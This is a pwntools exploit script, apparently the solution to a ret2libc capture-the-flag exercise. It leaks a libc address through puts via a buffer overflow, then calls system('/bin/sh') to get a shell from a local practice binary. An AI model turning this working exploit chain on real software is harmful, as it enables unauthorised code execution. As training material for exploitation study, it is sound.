from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc3_glibc223')
libc = ELF('./libc-2.23.so')

puts_plt = elf.plt['puts']
main = elf.symbols['main']
got_libc_start_main = elf.got['__libc_start_main']

p = process('./ret2libc3_glibc223')

payload1 = flat([
    b'A' * 0x70,
    puts_plt,
    main,
    got_libc_start_main,
])
p.sendlineafter(b'Can you find it !?', payload1)

leaked = u32(p.recv(4))
libc_base = leaked - libc.symbols['__libc_start_main']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))

log.info("leaked        = %s" % hex(leaked))
log.info("libc_base     = %s" % hex(libc_base))
log.info("system        = %s" % hex(system_addr))
log.info("binsh         = %s" % hex(binsh_addr))

payload2 = flat([
    b'A' * 0x68,
    system_addr,
    0xdeadbeef,
    binsh_addr,
])
p.sendlineafter(b'Can you find it !?', payload2)

p.interactive()